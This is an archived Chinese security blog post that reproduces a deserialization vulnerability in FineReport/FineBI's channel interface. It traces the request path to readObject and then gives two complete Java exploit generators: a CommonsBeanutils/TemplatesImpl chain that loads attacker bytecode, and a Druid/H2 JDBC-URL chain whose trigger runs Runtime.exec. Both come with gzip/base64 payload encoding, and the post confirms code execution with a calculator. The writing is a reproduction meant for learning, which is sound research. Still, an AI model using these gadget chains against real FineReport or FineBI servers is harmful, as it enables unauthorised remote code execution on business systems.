---
title: 帆软 FineReport/FineBI channel反序列化分析
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2024/08/%E5%B8%86%E8%BD%AF-FineReport-FineBI-channel%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E5%88%86%E6%9E%90
published_at: '2024-08-04'
archived_at: '2027-01-02'
category: 01-web-security
tags: []
summary: 随手记录一下 触发点分析我这里的代码是FineBI5.1.0的，在这个版本路由是通过注解形式实现的，因为是复现所以直接来到漏洞接口 可以看到这个channel接口就是我们漏洞点了，在这个文件的接口都是在/remote/design
  路由下 但是实际访问需要加上包名/decision/至于/webroot/应该就是整个项...
license: 版权归原作者所有
content_hash: sha256:c3c6ad75b4a17c330613ac5f75114eba1f559f97d177e418e4e03fe43facf1bf
---

> **原文标题**：帆软 FineReport/FineBI channel反序列化分析
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2024/08/%E5%B8%86%E8%BD%AF-FineReport-FineBI-channel%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E5%88%86%E6%9E%90>
> **发布日期**：2024-08-04 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

随手记录一下

## 触发点分析

我这里的代码是FineBI5.1.0的，在这个版本路由是通过注解形式实现的，因为是复现所以直接来到漏洞接口

![Untitled](./images/01.webp)

可以看到这个channel接口就是我们漏洞点了，在这个文件的接口都是在`/remote/design` 路由下

![Untitled](./images/02.webp)

但是实际访问需要加上包名/decision/至于/webroot/应该就是整个项目的目录名了，具体的路由定义没找到，只能这样猜测了，关于路由分析还是得再练练。。。

可以看到在channel接口下获取了request请求，将其转化为输入流，然后写进输出流（感觉Java的IO流也得好好学学，整的我一愣一愣的），过程中调用了
`WorkContext.handleMessage()` **对请求进行了处理，直接跟进这个方法

![Untitled](./images/03.webp)

然后`*messageListener`* 是`WorkspaceMessageHandler` 的对象自然也就跳转到这个接口了，这里实现了这个接口的类应该只有一个，我点击跟进直接就跳转了

![Untitled](./images/04.webp)

看到了类似反序列化的方法`deserializeInvocation` 跟进

![Untitled](./images/05.webp)

此时就得注意了，除了我们可控的参数流到了这里，后面还执行了一个`GZipSerializerWrapper.wrap(InvocationSerializer.getDefault())` 对于这个`wrap` 传入的是`InvocationSerializer` 类的实例，跟进这个`wrap`

![Untitled](./images/06.webp)

跟进这个类

![Untitled](./images/07.webp)

来到构造函数，可以看到这个`this.serializer` 即`InvocationSerializer` 类的实例，这个分析后面会有用，回到之前

```java
private Invocation deserializeInvocation(byte[] paramArrayOfbyte, FineResult paramFineResult) throws Exception {
    try {
        return SerializerHelper.<Invocation>deserialize(paramArrayOfbyte, GZipSerializerWrapper.wrap(InvocationSerializer.getDefault()));
    } catch (Exception exception) {
        paramFineResult.setResult(null);
        paramFineResult.setException(exception);
        throw exception;
    }
}
```

继续跟进这个`deserialize`

![Untitled](./images/08.webp)

可以看到可控参数流到了反序列化这里，反序列化器`paramSerializer` 即我们上面分析的
`GZipSerializerWrapper` 类，跟进`deserialize`

![Untitled](./images/09.webp)

此时很显然我们应该选第二个

![Untitled](./images/10.webp)

而这里的`this.serializer` 即我们上面分析的`InvocationSerializer` 类的实例，所以我们再次跟进
`deserialize`

![Untitled](./images/11.webp)

此时就选择第四个了，其实有调试的话完全不用这么分析，直接跟着跳就行了，但是我调试环境没弄好。。。

![Untitled](./images/12.webp)

出现了两个readObejct方法，即我们反序列化的终点了

## 链子构造

### CB链

构造链子简单的就是先找存不存在有历史漏洞的依赖，那样比较好找触发点，乍一看没看到熟悉的依赖，其实帆软都内置了，基本上在下面这个jar包

![Untitled](./images/13.webp)

明显的CB依赖，但是似乎并不知道版本，直接用源码的jar包即可

```java
import com.jcraft.jzlib.GZIPInputStream;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.beanutils.BeanComparator;
import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Base64;
import java.util.PriorityQueue;
import java.util.zip.GZIPOutputStream;

public class CB1 {
    public static void main(String[] args) throws Exception{
        byte[] bytes = Files.readAllBytes(Paths.get("E:\\evil.class"));
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_bytecodes", new byte[][]{bytes});
        setFieldValue(templates, "_name", "evil");
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());

        //无CC依赖
        BeanComparator beanComparator = new BeanComparator(null, String.CASE_INSENSITIVE_ORDER);

        PriorityQueue queue = new PriorityQueue(2, beanComparator);
        queue.add("a");
        queue.add("b");

        setFieldValue(beanComparator,"property", "outputProperties");
        setFieldValue(queue,"queue", new Object[]{templates,templates});

//        Serialize(queue);
        Unserialize("H4sIAAAAAAAAAK1Uz2/cRBh9s3Z2ky.....");

    }
    public static void Serialize(Object object) throws Exception{
        // 序列化
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(object);

        // 包装成ZIP
        final ByteArrayOutputStream baos3 = new ByteArrayOutputStream();
        final GZIPOutputStream gos3 = new GZIPOutputStream(baos3);
        gos3.write(baos.toByteArray());
        gos3.finish();

        String base64str = Base64.getEncoder().encodeToString(baos3.toByteArray());
        System.out.println(base64str);

    }
    public static void Unserialize(String base64str) throws Exception{

        final ByteArrayInputStream bais = new ByteArrayInputStream(Base64.getDecoder().decode(base64str));
        final GZIPInputStream gis = new GZIPInputStream(bais);
        ObjectInputStream ois = new ObjectInputStream(gis);
        ois.readObject();

    }
    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }
}
```

通过yakit发包比较方便，因为源码并没有进行base64解码，所以用yakit的fuzztag

![Untitled](./images/14.webp)

弹出计算器

![Untitled](./images/15.webp)

在5.1.18这个payload失效，原本的`InputStream`对象已被`JDKSerializer.CustomObjectInputStream` 如果类在黑名单则不进行反序列化

### 不知道叫什么链

这条链只公开了一小会文章就被下架了，下面这个poc是要带h2库的，默认不存在，默认存在的为hsqldb

```java
import com.fr.third.alibaba.druid.pool.DruidAbstractDataSource;
import com.fr.third.alibaba.druid.pool.DruidDataSource;
import com.fr.third.alibaba.druid.pool.xa.DruidXADataSource;
import com.fr.json.JSONArray;
import sun.misc.Unsafe;
import java.io.*;
import java.lang.reflect.Field;
import java.util.*;
import java.util.zip.GZIPInputStream;
import java.util.zip.GZIPOutputStream;

public class sql {
    public static void main(String[] args) throws Exception{
        String url = "jdbc:h2:mem:test;MODE=MSSQLServer;init=CREATE TRIGGER shell3 BEFORE SELECT ON\n" +
                "INFORMATION_SCHEMA.TABLES AS $$//javascript\n" +
                "java.lang.Runtime.getRuntime().exec('calc')\n" +
                "$$\n";
        DruidXADataSource druidXADataSource = new DruidXADataSource();
        druidXADataSource.setLogWriter(null);
        druidXADataSource.setStatLogger(null);
        druidXADataSource.setUrl(url);
        druidXADataSource.setInitialSize(1);
//        druidXADataSource.getXAConnection();

        //通过jackson触发getter即getXAConnection()，JSONArray的toString会调用jackson原生反序列化
        //即writeValueAsString，从而触发getter

        ArrayList<Object> arrayList = new ArrayList<>();
        arrayList.add(druidXADataSource);

        JSONArray objects = new JSONArray(arrayList);
//        objects.toString();

        Map textAndMnemonicHashMap1 = (Map) getUnsafe().allocateInstance(Class.forName("javax.swing.UIDefaults$TextAndMnemonicHashMap"));
        Map textAndMnemonicHashMap2 = (Map) getUnsafe().allocateInstance(Class.forName("javax.swing.UIDefaults$TextAndMnemonicHashMap"));

        //触发UIDefaults$TextAndMnemonicHashMap的get方法
        textAndMnemonicHashMap1.put(objects,"yy");
        textAndMnemonicHashMap2.put(objects,"zZ");

        Field transactionHistogram = DruidAbstractDataSource.class.getDeclaredField("transactionHistogram");
        transactionHistogram.setAccessible(true);
        transactionHistogram.set(druidXADataSource,null);

        Field initedLatch = DruidDataSource.class.getDeclaredField("initedLatch");
        initedLatch.setAccessible(true);
        initedLatch.set(druidXADataSource,null);

        Field field=HashMap.class.getDeclaredField("loadFactor");
        field.setAccessible(true);
        field.set(textAndMnemonicHashMap1,1);
        Field field1=HashMap.class.getDeclaredField("loadFactor");
        field1.setAccessible(true);
        field1.set(textAndMnemonicHashMap2,1);

        Hashtable<Object, Object> hashtable = new Hashtable<>();
        hashtable.put(textAndMnemonicHashMap1,1);
        hashtable.put(textAndMnemonicHashMap2,1);

        textAndMnemonicHashMap1.put(objects,null);
        textAndMnemonicHashMap2.put(objects,null);

//        Serialize(hashtable);
        Unserialize("H4sIAAAAAAAAAKVZXWwcVxW+69iJYzv+i2MnaZIacJuEtLslCW0aKyS.....");
    }
    public static void Serialize(Object object) throws Exception{
        // 序列化
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(object);

        // 包装成ZIP
        final ByteArrayOutputStream baos3 = new ByteArrayOutputStream();
        final GZIPOutputStream gos3 = new GZIPOutputStream(baos3);
        gos3.write(baos.toByteArray());
        gos3.finish();

        String base64str = Base64.getEncoder().encodeToString(baos3.toByteArray());
        System.out.println(base64str);

    }

    public static void Unserialize(String base64str) throws Exception{

        final ByteArrayInputStream bais = new ByteArrayInputStream(Base64.getDecoder().decode(base64str));
        final GZIPInputStream gis = new GZIPInputStream(bais);
        ObjectInputStream ois = new ObjectInputStream(gis);
        ois.readObject();

    }
    public static Unsafe getUnsafe() throws Exception {
        Field unsafeField = Unsafe.class.getDeclaredField("theUnsafe");
        unsafeField.setAccessible(true);
        Unsafe unsafe =(Unsafe) unsafeField.get(null);
        return unsafe;
    }
}
```

## 参考文章

[帆软 FineReport/FineBI channel反序列化漏洞分析_帆软反序列化-CSDN博客](https://blog.csdn.net/qq_51295677/article/details/131789320)

<https://forum.butian.net/share/2806>

<https://xz.aliyun.com/t/14800>
